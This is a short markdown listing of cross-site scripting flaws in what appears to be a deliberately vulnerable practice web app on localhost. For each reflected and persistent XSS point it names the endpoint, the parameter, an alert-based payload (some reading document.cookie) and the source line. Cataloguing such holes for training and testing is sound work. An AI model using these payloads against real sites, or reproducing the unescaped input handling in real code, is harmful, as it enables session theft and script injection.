# Cross Site Scripting
## Reflective
### URL: http://localhost/mva/search.php
* **Method:** GET
* **Parameter:** q
* **Payload:** <b onmouseover=alert('Wufff!')>click me!</b>
* **Related File:** [search.php](../blob/master/search.php) (38)

### URL: http://localhost/mva/post.php
* **Method:** POST
* **Parameter:** content
* **Payload:** Try+to+hack+<script>alert(document.cookie);</script>
* **Related Files:** [post.php](../blob/master/post.php) (31) & [libs/Article.php](../blob/master/libs/Article.php) (67)

### URL: http://localhost/mva/comment.php
* **Method:** POST
* **Parameter:** comment
* **Payload:** <script>alert(document.cookie);</script>
* **Related File:** [comment.php](../blob/master/comment.php) (30)


## Persistent
### URL: http://localhost/mva/index.php
* **Method:** GET
* **Note:** Result from XSS being injected from post.php
* **Related File:** [index.php](../blob/master/index.php) (34) & [libs/Article.php](../blob/master/libs/Article.php) (...)

### URL: http://localhost/mva/article.php
* **Method:** GET
* **Note:** Result from XSS being injected from post.php & comment.php
* **Related File:** [article.php](../blob/master/article.php) (43-50) & [libs/Article.php](../blob/master/libs/Article.php) (...)
